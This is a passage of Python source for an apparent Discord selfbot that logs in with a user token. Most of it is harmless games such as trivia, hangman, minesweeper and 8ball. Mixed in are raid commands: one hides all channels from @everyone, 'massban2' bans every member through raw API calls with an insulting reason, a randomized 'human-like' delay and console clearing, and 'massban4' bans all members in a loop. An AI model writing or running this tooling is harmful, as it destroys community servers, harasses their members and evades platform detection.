            await channel.set_permissions(ctx.guild.default_role, read_messages=False)
            print(f"{C.GREEN}Hid {channel.name}")
        except Exception as e:
            failed_hides.append(channel.name)
            print(f"{C.RED}Failed to hide {channel.name}: {e}")

    if failed_hides:
        await ctx.send(f"```arm\n{C.YELLOW}Failed to hide: {', '.join(failed_hides)}```", delete_after=3)
    else:
        await ctx.send(f"```arm\n{C.GREEN}Successfully hid all text channels from @everyone.```", delete_after=3)


### /// FUN CMDS \\\ ###

@vx.command()
async def remindme(ctx, time: int, *, reminder: str):
    await ctx.message.delete()
    await ctx.send(f"```arm\n{C.GREEN}Reminder set for {time} seconds.```", delete_after=5)
    await asyncio.sleep(time)
    await ctx.send(f"```arm\n{C.YELLOW}Reminder: {reminder}```")


@vx.command()
async def roll(ctx, sides: int = 6):
    result = random.randint(1, sides)
    await ctx.send(f"🎲 You rolled a {result} on a {sides}-sided dice!")


@vx.command()
async def coinflip(ctx):
    result = random.choice(["Heads", "Tails"])
    await ctx.send(f"🪙 The coin landed on {result}.")


@vx.command()
async def trivia(ctx):
    score = 0
    total_questions = len(trivia_questions)
    
    for q in trivia_questions:
        question = q['question']
        options = q['options']
        answer = q['answer']
        
        options_str = "\n".join(options)
        await ctx.send(f"❓ {question}\n{options_str}\nReply with your answer (e.g., A, B, C, D):")

        def check(msg):
            return msg.author == ctx.author and msg.channel == ctx.channel and msg.content.upper() in ["A", "B", "C", "D"]
        
        try:
            msg = await vx.wait_for('message', timeout=30.0, check=check)
            if msg.content.upper() == answer:
                score += 1
                await ctx.send("✅ Correct!")
            else:
                await ctx.send(f"❌ Incorrect! The correct answer was {options[ord(answer) - ord('A')].split('. ')[1]}.")
        except asyncio.TimeoutError:
            await ctx.send(f"⏳ Time's up! The correct answer was {options[ord(answer) - ord('A')].split('. ')[1]}.")

    await ctx.send(f"📝 Quiz finished! Your score: {score}/{total_questions}")


def get_hangman_visual(errors):
    stages = [
        "  \n  \n  \n  \n  \n  \n_________",
        "  |  \n  |  \n  |  \n  |  \n  |  \n  |  \n_________",
        "  |  \n  |  \n  |  \n  |  \n  |  \n  |  \n  |  \n_________",
        "  _______ \n  |     |  \n  |     O  \n  |     |  \n  |        \n  |        \n  |        \n_________",
        "  _______ \n  |     |  \n  |     O  \n  |    /|  \n  |        \n  |        \n  |        \n_________",
        "  _______ \n  |     |  \n  |     O  \n  |    /|\\ \n  |        \n  |        \n  |        \n_________",
        "  _______ \n  |     |  \n  |     O  \n  |    /|\\ \n  |    /   \n  |        \n  |        \n_________",
        "  _______ \n  |     |  \n  |     O  \n  |    /|\\ \n  |    / \\ \n  |        \n  |        \n_________"
    ]
    return stages[errors]

@vx.command()
async def hangman(ctx):
    await ctx.send("**Hangman Categories:**\n" + "\n".join(f"**{cat.capitalize()}**" for cat in categories.keys()))
    await ctx.send("Please choose a category by typing its name (e.g., `animals`).")

    def check(msg):
        return msg.author == ctx.author and msg.channel == ctx.channel and msg.content.lower() in categories.keys()

    try:
        msg = await vx.wait_for('message', timeout=30.0, check=check)
        category = msg.content.lower()
    except asyncio.TimeoutError:
        await ctx.send("⏳ Time's up! Please try again.")
        return
    word = random.choice(categories[category])
    word_display = ["_" for _ in word]
    guessed_letters = set()
    errors = 0
    max_errors = 7

    await ctx.send(f"**Category:** {category.capitalize()}\n{get_hangman_visual(errors)}\n{' '.join(word_display)}")

    while errors < max_errors and "_" in word_display:
        await ctx.send(f"Guess a letter (you have {max_errors - errors} tries left):")

        def check(msg):
            return msg.author == ctx.author and msg.channel == ctx.channel and len(msg.content) == 1 and msg.content.isalpha()
        try:
            guess_msg = await vx.wait_for('message', timeout=30.0, check=check)
            guess = guess_msg.content.lower()

            if guess in guessed_letters:
                await ctx.send("You already guessed that letter!")
                continue

            guessed_letters.add(guess)

            if guess in word:
                for i, letter in enumerate(word):
                    if letter == guess:
                        word_display[i] = guess
                await ctx.send(f"Good guess! {' '.join(word_display)}")
            else:
                errors += 1
                await ctx.send(f"Wrong guess! {get_hangman_visual(errors)}\n{' '.join(word_display)}")
                
        except asyncio.TimeoutError:
            await ctx.send("⏳ Time's up! Please try again.")
            return

    if "_" not in word_display:
        await ctx.send(f"🎉 Congratulations! You guessed the word: **{word}**")
    else:
        await ctx.send(f"Game over! The word was **{word}**. Better luck next time!")


@vx.command()
async def guessnumber(ctx, guess: int):
    number = random.randint(1, 100)
    if guess == number:
        await ctx.send(f"🎉 Congratulations! You guessed the number {number}.")
    else:
        await ctx.send(f"❌ Incorrect. The number was {number}.")


def get_hint(word, guessed_letters):
    hint = ''.join([letter if letter in guessed_letters else '_' for letter in word])
    return hint

user_scores = {}

@vx.command()
async def wordguess(ctx, difficulty='medium'):
    if difficulty not in word_lists:
        await ctx.send("Please choose a valid difficulty: easy, medium, or hard.")
        return

    words = word_lists[difficulty]
    word = random.choice(words)
    scrambled = ''.join(random.sample(word, len(word)))
    guessed_letters = set()
    attempts = 3  
    await ctx.send(f"🔤 Unscramble the word: `{scrambled}`\nYou have {attempts} attempts left.\nType `hint` for a hint if needed.")

    def check(msg):
        return msg.author == ctx.author and msg.channel == ctx.channel
    while attempts > 0:
        try:
            msg = await vx.wait_for('message', timeout=30.0, check=check)
            user_input = msg.content.lower()
            if user_input == 'hint':
                hint = get_hint(word, guessed_letters)
                await ctx.send(f"🕵️ Hint: {hint}")
                continue
            if user_input == word:
                user_scores[ctx.author] = user_scores.get(ctx.author, 0) + 1
                await ctx.send(f"🎉 Correct! The word was `{word}`.\nYour score: {user_scores[ctx.author]}")
                return

            attempts -= 1
            await ctx.send(f"❌ Incorrect. You have {attempts} attempts left.")

        except asyncio.TimeoutError:
            await ctx.send(f"⏳ Time's up! The word was `{word}`.")
            return

    await ctx.send(f"Game over! The word was `{word}`.")


@vx.command(aliases = ["rps", "rockpaperscissors"])
async def playrockpaper(ctx, choice: str):
    choices = ["rock", "paper", "scissors"]
    if choice not in choices:
        await ctx.send("🚫 Invalid choice. Please choose rock, paper, or scissors.")
        return
    bot_choice = random.choice(choices)
    if choice == bot_choice:
        result = "It's a tie!"
    elif (choice == "rock" and bot_choice == "scissors") or \
         (choice == "paper" and bot_choice == "rock") or \
         (choice == "scissors" and bot_choice == "paper"):
        result = "You win!"
    else:
        result = "You lose!"

    await ctx.send(f"🤖 Bot chose {bot_choice}. {result}")


@vx.command()
async def triviaquiz(ctx):
    question_list = list(questions.items())
    random.shuffle(question_list)

    score = 0

    for question, options in question_list:
        await ctx.send(f"❓ {question}\n" + "\n".join(options[:4]))
        
        def check(msg):
            return msg.author == ctx.author and msg.channel == ctx.channel and msg.content.upper() in ["A", "B", "C", "D"]
        
        try:
            msg = await vx.wait_for('message', timeout=30.0, check=check)
            answer = msg.content.upper()
            correct_answer = options[4]
            if answer == correct_answer:
                await ctx.send(f"✅ Correct!")
                score += 1
            else:
                await ctx.send(f"❌ Incorrect! The correct answer was {options[ord(correct_answer) - ord('A')]}.")

        except asyncio.TimeoutError:
            await ctx.send(f"⏳ Time's up! The correct answer was {options[ord(correct_answer) - ord('A')]}.")

    await ctx.send(f"📝 Quiz finished! Your score: {score}/{len(questions)}")


@vx.command()
async def whodunnit(ctx):
    intro = "🕵️‍♂️ A mysterious event has occurred, and we need your help to find the culprit! Here are the suspects:"
    suspects_list = '\n'.join([f"{name}: {profile}" for name, profile in suspects.items()])
    await ctx.send(f"{intro}\n{suspects_list}\n\nType `!clue` to get a clue or make your guess.")
    def check(msg):
        return msg.author == ctx.author and msg.channel == ctx.channel
    clues_given = 0
    max_clues = 3
    async def give_clue():
        nonlocal clues_given
        if clues_given < max_clues:
            clue = random.choice(clues[culprit])
            clues[culprit].remove(clue)
            clues_given += 1
            await ctx.send(f"🔍 Clue {clues_given}: {clue}")
        else:
            await ctx.send(f"No more clues available.")
    try:
        while True:
            msg = await vx.wait_for('message', timeout=60.0, check=check)

            if msg.content.lower() == '!clue':
                await give_clue()
            elif msg.content in suspects:
                if msg.content == culprit:
                    await ctx.send(f"🎉 Correct! The culprit was {culprit}.")
                    break
                else:
                    await ctx.send(f"❌ Incorrect. The culprit was {culprit}.")
                    break
            else:
                await ctx.send(f"❓ Please type `!clue` for a clue or guess a suspect from the list.")
    except asyncio.TimeoutError:
        await ctx.send(f"⏳ Time's up! The culprit was {culprit}.")


@vx.command()
async def battle(ctx, opponent: discord.Member):
    actions = ["attack", "defend", "heal"]
    user_action = random.choice(actions)
    opponent_action = random.choice(actions)
    result = "It's a tie!"
    if user_action == "attack" and opponent_action == "defend":
        result = "You won the battle!"
    elif user_action == "heal" and opponent_action == "attack":
        result = "You survived the battle!"
    elif user_action == opponent_action:
        result = "It's a tie!"

    await ctx.send(f"⚔️ {ctx.author.name} vs {opponent.name}\nYour action: {user_action}\nOpponent's action: {opponent_action}\nResult: {result}")


@vx.command()
async def lotto(ctx):
    winning_numbers = sorted(random.sample(range(1, 50), 6))
    await ctx.send(f"🎰 Lottery Numbers: {', '.join(map(str, winning_numbers))}")


leaderboard = {}

@vx.command()
async def quiz(ctx, difficulty="easy"):
    if difficulty not in questions1:
        await ctx.send("❌ Invalid difficulty level. Please choose 'easy', 'medium', or 'hard'.")
        return

    quiz_questions = random.sample(questions1[difficulty], k=min(len(questions1[difficulty]), 5))
    score = 0
    total_time = 0

    for q in quiz_questions:
        await ctx.send(f"❓ {q['question']}\n" + "\n".join(q['options']))

        def check(msg):
            return msg.author == ctx.author and msg.channel == ctx.channel and msg.content.upper() in ["A", "B", "C"]

        try:
            start_time = asyncio.get_event_loop().time()
            msg = await vx.wait_for('message', timeout=30.0, check=check)
            response_time = asyncio.get_event_loop().time() - start_time

            total_time += response_time
            if msg.content.upper() == q['answer']:
                score += 1
                await ctx.send(f"✅ Correct! Your answer was {msg.content.upper()}.")
            else:
                await ctx.send(f"❌ Incorrect! The correct answer was {q['answer']}.")
        except asyncio.TimeoutError:
            await ctx.send(f"⏳ Time's up! The correct answer was {q['answer']}.")

    await ctx.send(f"📝 Quiz finished! Your score: {score}/{len(quiz_questions)}")
    await ctx.send(f"⏱ Total time taken: {total_time:.2f} seconds")
    user_id = str(ctx.author.id)
    if user_id not in leaderboard:
        leaderboard[user_id] = 0
    leaderboard[user_id] = max(leaderboard[user_id], score)
    top_scores = sorted(leaderboard.items(), key=lambda x: x[1], reverse=True)[:5]
    leaderboard_message = "🏆 Leaderboard:\n" + "\n".join([f"<@{uid}>: {score}" for uid, score in top_scores])
    await ctx.send(leaderboard_message)


@vx.command()
async def mysterybox(ctx):
    items = ["Gold", "Silver", "Bronze", "Nothing"]
    result = random.choice(items)
    await ctx.send(f"🎁 You opened a mystery box and got: {result}")


@vx.command()
async def randomfact(ctx):
    """Get a random fact."""
    facts = [
        "Honey never spoils.",
        "A day on Venus is longer than a year on Venus.",
        "Bananas are berries, but strawberries aren't.",
        "Humans share 60% of their DNA with bananas."
    ]
    fact = random.choice(facts)
    await ctx.send(f"🧠 Did you know? {fact}")


@vx.command()
async def fortune(ctx):
    """Gives a random fortune."""
    fortunes = [
        "You will have a pleasant surprise.",
        "Something you lost will soon be found.",
        "You will achieve your goals.",
        "A great opportunity is coming your way."
    ]
    await ctx.send(f"🔮 Fortune: {random.choice(fortunes)}")


@vx.command()
async def minesweeper(ctx, size: int=5):
    await ctx.message.delete()
    size = max(min(size, 8), 2)
    bombs = [[random.randint(0, size - 1), random.randint(0, size - 1)] for x in range(int(size - 1))]
    is_on_board = lambda x, y: 0 <= x < size and 0 <= y < size
    has_bomb = lambda x, y: [i for i in bombs if i[0] == x and i[1] == y]
    message = "**Click to play**:\n"
    for y in range(size):
        for x in range(size):
            tile = "||{}||".format(chr(11036))
            if has_bomb(x, y):
                tile = "||{}||".format(chr(128163))
            else:
                count = 0
                for xmod, ymod in sweeperoffets:
                    if is_on_board(x + xmod, y + ymod) and has_bomb(x + xmod, y + ymod):
                        count += 1
                if count != 0:
                    tile = "||{}||".format(sweepernumbers[count - 1])
            message += tile
        message += "\n"
    await ctx.send(message)


custom_responses = []
response_counts = {'affirmative': 0, 'negative': 0, 'neutral': 0, 'dank_meme': 0}

@vx.command(aliases = ["8ball"])
async def eightball(ctx, *, question: str):
    response_type = random.choices(
        ['affirmative', 'negative', 'neutral', 'dank_meme'], 
        [0.25, 0.25, 0.25, 0.25]
    )[0]
    if custom_responses and random.random() < 0.1:  
        response = random.choice(custom_responses)
    else:
        response = random.choice(responses[response_type])
    response_counts[response_type] += 1
    await ctx.send(f"🎱 **Question:** {question}\n**Answer:** {response}")

@vx.command()
async def addresponse(ctx, *, response: str):
    if response in custom_responses:
        await ctx.send("❌ This response already exists.")
    else:
        custom_responses.append(response)
        await ctx.send("✅ Custom response added!")

@vx.command()
async def stats(ctx):
    total_responses = sum(response_counts.values())
    stats = "\n".join([f"{key.capitalize()}: {value} ({(value/total_responses*100 if total_responses > 0 else 0):.2f}%)"
                       for key, value in response_counts.items()])

    response = (f"📊 **8ball Statistics:**\n"
                f"Total Responses: {total_responses}\n"
                f"Response Breakdown:\n{stats}")
    
    await ctx.send(response)


@commands.command(aliases=['changehypesquad'])
async def hypesquad(ctx, house: str):
    await ctx.message.delete()
    headers = {
        'Authorization': f'{token}',
        'Content-Type': 'application/json',
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) DiscordBot/1.0 Chrome/91.0.4472.124 Safari/537.36'
    }
    houses = {
        "bravery": 1,
        "brilliance": 2,
        "balance": 3
    }
    if house not in houses and house != "random":
        await ctx.send("```arm\nInvalid house name. Please choose from `bravery`, `brilliance`, `balance`, or `random`.```", delete_after = 4)
        return
    if house == "random":
        house_id = random.choice(list(houses.values()))
    else:
        house_id = houses[house]

    payload = {'house_id': house_id}
    try:
        response = requests.post(
            'https://discord.com/api/v6/hypesquad/online',
            headers=headers,
            json=payload,
            timeout=10
        )
        if response.status_code == 204:
            await ctx.send(f"✅ Successfully changed to the `{house}` house.")
        else:
            await ctx.send(f"❌ Failed to change house. Status code: {response.status_code}")
        
    except requests.RequestException as e:
        await ctx.send(f"❌ An error occurred: {e}")


@vx.command()
async def passwordgen(ctx, length: int):
    import string
    chars = string.ascii_letters + string.digits + string.punctuation
    password = ''.join(random.choice(chars) for _ in range(length))
    await ctx.send(f"Your generated password is: {password}")


@vx.command()
async def funfact(ctx):
    fact = random.choice(facts)
    await ctx.send(f"🧠 **Fun Fact:** {fact}")


@vx.command()
async def quote(ctx):
    quote = random.choice(quotes)
    await ctx.send(f"📜 **Quote:** {quote}")


@vx.command()
async def randomemoji(ctx):
    emojis = ctx.guild.emojis
    if not emojis:
        await ctx.send("🚫 No custom emojis available in this server.")
        return
    random_emoji = random.choice(emojis)
    await ctx.send(f"Random Emoji: {random_emoji}")

# /// MASSBAN \\\
@vx.command()
async def massban2(ctx, *, reason="ZYNIX FUCKED YOU ."):
    await ctx.message.delete()
    whitelist = [1273602930716704780]
    headers = {'Authorization': token}
    tasks = []
    bot_id = vx.user.id
    
    async with aiohttp.ClientSession() as session:
        for member in ctx.guild.members:
            if member.id not in whitelist and member.id != ctx.author.id and member.id != bot_id:
                
                payload = {'reason': reason}
                tasks.append(asyncio.create_task(session.put(f'https://discord.com/api/v9/guilds/{ctx.guild.id}/bans/{member.id}', headers=headers, json=payload)))
                print(f"Banned: {member} | Reason: {reason}")

        
        await asyncio.sleep(random.uniform(1.2, 3.8))  # Human-like variation

        
        os.system("cls" if os.name == "nt" else "clear")
        print("Console cleared")

        
        await asyncio.gather(*tasks)

@vx.command()
@commands.has_permissions(ban_members=True)
async def massban4(ctx):
    await ctx.message.delete()

    try:
        banned_count = 0
        failed_bans = []

        # Iterate through all the members in the guild
        for member in ctx.guild.members:
            # Skip the bot itself and the user running the command
            if member == ctx.author or member == ctx.guild.me:
                continue

            try:
                # Attempt to ban the member
                await member.ban(reason="Mass ban initiated by bot.")
                banned_count += 1
                await ctx.send(f"```arm\n{member.name}#{member.discriminator} has been banned```", delete_after=2)
            except Exception as e:
                # Log any failed ban attempts
                failed_bans.append(f"{member.name}#{member.discriminator}: {str(e)}")

        # Send a summary of the bans
        await ctx.send(f"```arm\nMass ban complete. {banned_count} members banned.```", delete_after=5)

        # Report any failed bans via DM
        if failed_bans:
            failed_bans_str = "\n".join(failed_bans)
            if len(failed_bans_str) > 2000:
                for i in range(0, len(failed_bans_str), 2000):
                    await ctx.author.send(failed_bans_str[i:i+2000])
            else:
                await ctx.author.send(failed_bans_str)

    except Exception as e:
        await ctx.send(f"```arm\nError occurred during mass ban: {e}```")


### RUN ###

try:
    vx.run(token, bot=False)
except discord.LoginFailure:
    os.system('cls') 
    print(f"{C.RED}Failed to log in.")
except discord.HTTPException as e:
    os.system('cls') 
    print(f"{C.RED}Exception occurred:{C.LIGHTRED_EX} {e}")

